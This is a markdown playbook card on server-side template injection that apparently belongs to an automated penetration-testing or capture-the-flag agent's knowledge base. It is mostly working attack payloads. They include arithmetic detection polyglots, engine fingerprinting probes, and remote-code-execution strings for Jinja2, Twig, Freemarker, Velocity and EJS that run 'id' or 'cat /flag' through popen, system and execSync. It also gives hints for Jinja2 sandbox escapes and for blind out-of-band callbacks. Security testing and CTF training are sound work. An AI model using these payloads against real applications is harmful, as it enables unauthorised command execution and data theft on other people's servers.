---
id: web/ssti
title: Server-Side Template Injection (SSTI)
domain: web
tags: [ssti, template, jinja2, twig, freemarker, velocity, smarty, mako, ejs, rce]
triggers: [template, render, preview, greeting, name, 500, jinja, twig, freemarker, expression]
summary: Detect SSTI with arithmetic polyglots, fingerprint the template engine, and escalate to file read or RCE.
---
# Server-Side Template Injection (SSTI)

## 1. Detection Polyglots
Inject into every reflected/text-rendered parameter (query, JSON, form, headers, filename):
```text
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
{{7*'7'}}
```
- `49` in response => expression evaluated (SSTI).
- `{{7*'7'}}` returns `7777777` (Jinja2/Twig) vs `49` (some engines) — helps fingerprint.
- If raw `{{7*7}}` is reflected, no SSTI (or client-side template injection; check DOM XSS separately).

## 2. Engine Fingerprinting
| Payload | Result | Engine |
| :--- | :--- | :--- |
| `{{7*7}}` -> 49 | `{{7*'7'}}` -> 7777777 | Jinja2 / Twig |
| `{{7*7}}` -> 49 | `{{7*'7'}}` -> 49 | Tornado / Django? (Django doesn't eval) |
| `${7*7}` -> 49 | `${"".getClass()...}` | Freemarker / JSP EL |
| `#{7*7}` -> 49 | | Spring EL / OGNL |
| `<%= 7*7 %>` -> 49 | | ERB / EJS / ASP |
| `*{7*7}` -> 49 | | Thymeleaf (Spring) |

Verify with engine-specific probes:
- Jinja2: `{{config}}`, `{{self.__class__.__mro__}}`
- Twig: `{{_self.env.registerUndefinedFilterCallback("system")}}`
- Freemarker: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
- Velocity: `#set($x=''.class.forName('java.lang.Runtime').getRuntime().exec('id'))`
- EJS: `<%= global.process.mainModule.require('child_process').execSync('id') %>`
- Smarty: `{$smarty.version}` / `{php}...{/php}` (older)

## 3. Escalation to RCE / File Read
**Jinja2 (Python)**:
```python
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('cat /flag').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}   # find subprocess.Popen
```
**Twig (PHP)**: `{{['id']|filter('system')}}` or `{{['cat /flag']|map('system')|join}}` (version-dependent); older Twig `_self.env`.
**Freemarker/Java**: `?new()` Execute, `ObjectConstructor`, `JythonRuntime`.
**EJS/Node**: `process.mainModule.require('child_process').execSync('cat /flag')`.

**Blind SSTI** (no reflection): use time delays (`{{7*7}}` vs sleep payload) or DNS/HTTP callback via `curl` to your own listener (if permitted), or write output into a file/response header.

## 4. Context Matters
- If input lands inside an existing template expression/string, break out with `"}}` or `'}}` before payload.
- If input is rendered in an email/PDF/error page, trigger that path.
- Check client-side frameworks (Angular/Vue) for CSTI (`{{constructor.constructor('alert(1)')()}}`) — usually lower value unless XSS-to-admin.

## Pitfalls
- `{{7*7}}` may be filtered; try whitespace/newline variants and URL encoding.
- Sandboxed Jinja2 blocks `__globals__`/`__subclasses__`; try `attr`, `|attr()`, `request.application`, or known sandbox escapes.
- Record the exact engine and working payload in `facts.jsonl`; reuse it for all similar endpoints.
